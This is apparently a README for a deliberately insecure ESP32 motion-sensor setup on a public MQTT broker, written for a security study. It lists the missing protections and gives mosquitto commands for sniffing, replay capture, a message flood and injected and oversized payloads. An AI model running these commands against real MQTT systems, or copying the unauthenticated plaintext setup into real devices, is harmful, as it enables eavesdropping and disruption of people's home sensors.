# ⚠️ SecureHome IoT — Vulnerable Configuration (HiveMQ)

> **WARNING: This code is intentionally insecure. It is provided for educational purposes only to demonstrate MQTT security vulnerabilities. Do NOT use in production.**

---

## 📋 Overview

This is the **vulnerable version** of the SecureHome IoT PIR motion detection system. It connects to the public HiveMQ broker without any security measures — no TLS, no authentication, no ACL, no payload validation.

It is used as the **baseline attack surface** in our security study, allowing us to demonstrate real-world MQTT vulnerabilities before applying remediation.

---

## 🔧 Hardware Components

| Component | Pin | Role |
|-----------|-----|------|
| ESP32 DevKit v1 | — | Main microcontroller |
| PIR Motion Sensor | D14 (OUT), 3V3, GND | Motion detection |
| Red LED + 220Ω resistor | D2 | Motion alert indicator |
| Green LED + 220Ω resistor | D4 | System status indicator |

**Wiring:**
```
ESP32 3V3  → PIR VCC
ESP32 GND  → PIR GND
ESP32 D14  → PIR OUT
ESP32 D2   → 220Ω → Red LED → GND
ESP32 D4   → 220Ω → Green LED → GND
```

---

## 📁 Files

```
vulnerable/
├── sketch.ino          # Arduino code for ESP32 (no security)
├── diagram.json        # Wokwi circuit diagram
└── flow.json           # Node-RED vulnerable flow (HiveMQ)
```

---

## ⚙️ Configuration

| Parameter | Value |
|-----------|-------|
| Broker | `broker.hivemq.com` |
| Port | `1883` (plaintext, no TLS) |
| Authentication | ❌ None |
| Client ID | `ESP32_PIR_Vulnerable` |
| Topics | `securehome/motion/alert`, `securehome/esp32/status` |

---

## 📦 Libraries Used

```cpp
#include <WiFi.h>        // WiFi connectivity
#include <PubSubClient.h> // MQTT client
```

> Note: `WiFiClientSecure` is intentionally **NOT** used. Plain `WiFiClient` is used instead, meaning all traffic is unencrypted.

---

## 🔴 What This Code Does NOT Have

| Missing Security Feature | Impact |
|--------------------------|--------|
| TLS/SSL encryption | All data visible in plaintext |
| Authentication credentials | Anyone can connect and publish |
| ACL rules | Any topic accessible by anyone |
| Payload validation | Malformed/malicious data accepted |
| Rate limiting | Unlimited message flood possible |
| Watchdog | ESP32 freeze = manual reboot required |
| Last Will Testament | Disconnection not detectable |
| Debounce | Multiple alerts per single event |

---

## 🚀 How to Run (Wokwi Simulation)

1. Open [Wokwi](https://wokwi.com)
2. Create a new ESP32 project
3. Upload `sketch.ino` and `diagram.json`
4. Click **Start Simulation**
5. Green LED turns ON → system connected to HiveMQ
6. Click the PIR sensor → Red LED flashes → motion alert published

---

## 🔴 Node-RED Setup

1. Install Node-RED: `npm install -g node-red`
2. Install dashboard: `npm install node-red-dashboard` via Manage Palette
3. Import `flow.json` via **Menu → Import**
4. Click **Deploy**
5. Open dashboard at `http://127.0.0.1:1880/ui`
6. Navigate to the **⚠️ VULNERABLE** tab

---

## 🧪 Demonstrated Attacks

All of the following attacks succeed on this configuration:

### 1. Data Sniffing
```cmd
mosquitto_sub -h broker.hivemq.com -p 1883 -t "securehome/#"
```
All sensor data visible in real time with no credentials.

### 2. Packet Capture
```cmd
mosquitto_sub -h broker.hivemq.com -p 1883 -t "securehome/#" -C 1
```
Captures a full message for replay attacks.

### 3. DDoS Flood
```cmd
for /L %i in (1,1,50) do mosquitto_pub -h broker.hivemq.com -p 1883 -t securehome/motion/alert -m "{\"detected\":true,\"sensor\":\"pir-01\",\"device\":\"esp32-group4\"}"
```
50 messages accepted with no throttling — dashboard flooded.

### 4. Payload Injection
```cmd
mosquitto_pub -h broker.hivemq.com -p 1883 -t securehome/motion/alert -m "{\"hack\":true,\"sql\":\"DROP TABLE users\"}"
```
Malicious payload accepted and displayed as a legitimate alert.

### 5. Oversized Payload
```cmd
mosquitto_pub -h broker.hivemq.com -p 1883 -t securehome/motion/alert -m "{\"detected\":true,\"sensor\":\"pir-01\",\"device\":\"attacker\",\"data\":\"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\"}"
```
Payload over 500 bytes accepted without filtering.

---

## 🔍 Vulnerabilities Found

| # | Vulnerability | Criticality |
|---|--------------|-------------|
| 1 | Port 1883 plaintext open | 🔴 Critical |
| 2 | TLS not enforced | 🔴 Critical |
| 3 | No authentication | 🔴 Critical |
| 4 | No ACL | 🔴 Critical |
| 5 | Data sniffing possible | 🔴 Critical |
| 6 | No payload validation | 🟠 High |
| 7 | No rate limiting | 🟠 High |
| 8 | No anomaly detection | 🟠 High |
| 9 | No LWT | 🟡 Medium |
| 10 | No Watchdog | 🟡 Medium |

---

## ➡️ See Secure Version

See [`README_SECURE.md`](./README_SECURE.md) for the remediated version using EMQX Cloud with TLS, authentication, ACL, rate limiting, and payload validation.
